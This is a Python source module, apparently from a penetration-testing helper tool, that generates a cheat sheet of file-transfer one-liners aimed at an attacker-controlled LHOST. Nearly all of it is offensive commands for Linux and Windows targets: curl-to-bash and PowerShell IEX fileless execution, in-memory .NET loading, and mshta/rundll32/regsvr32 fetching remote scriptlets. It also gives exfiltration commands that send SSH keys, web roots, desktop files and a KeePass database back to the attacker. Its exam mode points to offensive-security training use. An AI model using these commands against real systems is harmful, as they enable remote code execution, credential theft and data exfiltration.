"""Ready-to-paste transfer one-liners, LHOST/port pre-filled.

Every command is generated from the live LHOST/port — nothing is hardcoded.
Grouped by target OS and by direction:
  download  = attacker → target (getting tools on)
  exfil     = target → attacker (getting loot back)
"""
from __future__ import annotations

from . import display as d


def linux_download(lhost: str, port: int, f: str) -> list[tuple[str, list[str]]]:
    base = f"http://{lhost}:{port}"
    return [
        ("wget / curl", [
            f"wget {base}/{f} -O /tmp/{f} && chmod +x /tmp/{f}",
            f"curl -s -o /tmp/{f} {base}/{f} && chmod +x /tmp/{f}",
            f"curl -s {base}/{f} | bash          # run without touching disk",
        ]),
        ("no wget/curl on the box", [
            f"# bash /dev/tcp — works on any bash with network access",
            f"exec 3<>/dev/tcp/{lhost}/{port}; "
            f"printf 'GET /{f} HTTP/1.0\\r\\n\\r\\n' >&3; cat <&3 > /tmp/{f}",
            f"python3 -c \"import urllib.request;urllib.request.urlretrieve('{base}/{f}','/tmp/{f}')\"",
            f"php -r \"file_put_contents('/tmp/{f}', file_get_contents('{base}/{f}'));\"",
            f"perl -e 'use LWP::Simple; getstore(\"{base}/{f}\", \"/tmp/{f}\");'",
        ]),
        ("netcat", [
            f"# attacker:  nc -lvnp {port} < {f}",
            f"# target:    nc {lhost} {port} > /tmp/{f}",
            f"# no -e / no listener close: nc -q 1 {lhost} {port} < file",
        ]),
        ("base64 round-trip (paste through a shell)", [
            f"# attacker:  base64 -w0 {f}   → copy the blob",
            f"# target:    echo '<BLOB>' | base64 -d > /tmp/{f}; chmod +x /tmp/{f}",
            f"# verify both ends:  md5sum {f}",
        ]),
        ("tftp", [
            f"tftp -i {lhost} GET {f}",
            f"atftp --get -r {f} -l /tmp/{f} {lhost}",
        ]),
    ]


def linux_exfil(lhost: str, port: int, f: str) -> list[tuple[str, list[str]]]:
    base = f"http://{lhost}:{port}"
    return [
        ("HTTP upload (markserve --upload)", [
            f"curl -s -X POST --data-binary @/tmp/{f} '{base}/upload?name={f}'",
            f"curl -s -T /tmp/{f} {base}/{f}          # PUT",
            f"curl -s -F 'file=@/tmp/{f}' {base}/upload   # multipart",
            f"wget --post-file=/tmp/{f} '{base}/upload?name={f}' -O -",
        ]),
        ("netcat", [
            f"# attacker:  nc -lvnp {port} > loot.tar",
            f"# target:    nc {lhost} {port} < /tmp/loot.tar",
            f"# target (no nc): cat /tmp/loot.tar > /dev/tcp/{lhost}/{port}",
        ]),
        ("base64 through the shell", [
            "tar czf - /home/user/.ssh | base64 -w0",
            "# paste locally:  echo '<BLOB>' | base64 -d > loot.tar.gz",
        ]),
        ("scp / ssh (when you have creds)", [
            f"scp /tmp/{f} kali@{lhost}:/tmp/",
            f"tar czf - /var/www | ssh kali@{lhost} 'cat > web.tar.gz'",
        ]),
    ]


def windows_download(lhost: str, port: int, f: str) -> list[tuple[str, list[str]]]:
    base = f"http://{lhost}:{port}"
    return [
        ("certutil (cmd.exe — most reliable)", [
            f"certutil -urlcache -split -f {base}/{f} C:\\Windows\\Temp\\{f}",
            f"certutil -urlcache -split -f {base}/{f} %TEMP%\\{f}",
            "certutil -urlcache -split -f * delete   # clear the cache afterwards",
        ]),
        ("PowerShell — download to disk", [
            f"powershell -c \"Invoke-WebRequest {base}/{f} -OutFile C:\\Windows\\Temp\\{f}\"",
            f"powershell -c \"(New-Object Net.WebClient).DownloadFile('{base}/{f}','C:\\Windows\\Temp\\{f}')\"",
            f"powershell -c \"curl {base}/{f} -o C:\\Windows\\Temp\\{f}\"   # curl alias / real curl.exe on 1803+",
        ]),
        ("PowerShell — fileless (in-memory)", [
            f"powershell -c \"IEX(New-Object Net.WebClient).DownloadString('{base}/{f}')\"",
            f"powershell -nop -w hidden -c \"iex(iwr {base}/{f} -UseBasicParsing)\"",
            f"powershell -c \"[Reflection.Assembly]::Load((New-Object Net.WebClient)"
            f".DownloadData('{base}/{f}')).EntryPoint.Invoke($null,$null)\"   # .NET exe in memory",
        ]),
        ("bitsadmin (survives when WebClient is blocked)", [
            f"bitsadmin /transfer j /download /priority high {base}/{f} C:\\Windows\\Temp\\{f}",
            f"bitsadmin /create j & bitsadmin /addfile j {base}/{f} C:\\Windows\\Temp\\{f}"
            " & bitsadmin /resume j & bitsadmin /complete j",
        ]),
        ("LOLBins", [
            f"mshta {base}/payload.hta",
            f"rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";"
            f"document.write();GetObject(\"script:{base}/x.sct\")",
            f"regsvr32 /s /n /u /i:{base}/x.sct scrobj.dll",
        ]),
        ("SMB copy (impacket-smbserver on the attacker)", [
            f"copy \\\\{lhost}\\share\\{f} C:\\Windows\\Temp\\{f}",
            f"\\\\{lhost}\\share\\{f}          # run straight off the share, no drop",
            f"net use Z: \\\\{lhost}\\share /user:m m & copy Z:\\{f} .",
        ]),
        ("tftp (needs the optional TFTP client feature)", [
            f"tftp -i {lhost} GET {f} C:\\Windows\\Temp\\{f}",
        ]),
        ("certreq / VBScript fallbacks", [
            f"certreq -Post -config {base}/upload C:\\Windows\\win.ini",
            f"cscript //nologo wget.vbs {base}/{f} {f}",
        ]),
    ]


def windows_exfil(lhost: str, port: int, f: str) -> list[tuple[str, list[str]]]:
    base = f"http://{lhost}:{port}"
    return [
        ("PowerShell upload (markserve --upload)", [
            f"powershell -c \"(New-Object Net.WebClient)"
            f".UploadFile('{base}/upload?name={f}','C:\\Windows\\Temp\\{f}')\"",
            f"powershell -c \"Invoke-RestMethod -Uri {base}/{f} -Method Put "
            f"-InFile C:\\Windows\\Temp\\{f}\"",
            f"curl.exe -T C:\\Windows\\Temp\\{f} {base}/{f}",
        ]),
        ("certreq POST (works when PowerShell is locked down)", [
            f"certreq.exe -Post -config {base}/upload C:\\Windows\\Temp\\{f}",
        ]),
        ("SMB copy back", [
            f"copy C:\\Windows\\Temp\\{f} \\\\{lhost}\\share\\",
            f"xcopy /s C:\\Users\\Administrator\\Desktop \\\\{lhost}\\share\\loot\\",
        ]),
        ("base64 through the shell", [
            f"powershell -c \"[Convert]::ToBase64String([IO.File]::ReadAllBytes"
            f"('C:\\Windows\\Temp\\{f}'))\"",
            "# locally:  echo '<BLOB>' | base64 -d > loot.bin",
            "certutil -encode secret.kdbx out.b64 & type out.b64",
        ]),
        ("netcat", [
            f"# attacker:  nc -lvnp {port} > loot.zip",
            f"# target:    nc.exe {lhost} {port} < C:\\Windows\\Temp\\loot.zip",
        ]),
    ]


def print_cheatsheet(lhost: str, port: int, filename: str, os_filter: str = "all",
                     direction: str = "all", exam: bool = False) -> None:
    f = filename
    groups: list[tuple[str, list[tuple[str, list[str]]]]] = []

    if os_filter in ("all", "linux"):
        if direction in ("all", "download"):
            groups.append(("LINUX TARGET — DOWNLOAD (attacker → target)",
                           linux_download(lhost, port, f)))
        if direction in ("all", "exfil"):
            groups.append(("LINUX TARGET — EXFIL (target → attacker)",
                           linux_exfil(lhost, port, f)))
    if os_filter in ("all", "windows"):
        if direction in ("all", "download"):
            groups.append(("WINDOWS TARGET — DOWNLOAD (attacker → target)",
                           windows_download(lhost, port, f)))
        if direction in ("all", "exfil"):
            groups.append(("WINDOWS TARGET — EXFIL (target → attacker)",
                           windows_exfil(lhost, port, f)))

    for title, blocks in groups:
        d.section(title)
        if exam:
            # exam mode: only the first (most reliable) command of each block
            for name, cmds in blocks:
                first = next((c for c in cmds if not c.startswith("#")), None)
                if first:
                    print(f"  {d.DIM('$')} {first}")
            continue
        for name, cmds in blocks:
            d.cmd_block(name, cmds)
        print()

    if not exam:
        d.section("SERVE THESE FROM markserve")
        d.cmd_block("attacker side", [
            f"markserve serve --port {port}                    # downloads only",
            f"markserve serve --port {port} --upload           # + loot coming back",
            f"markserve serve --port {port} --upload --auth m:m  # basic auth",
            "markserve smb                                    # impacket SMB one-liner",
        ])
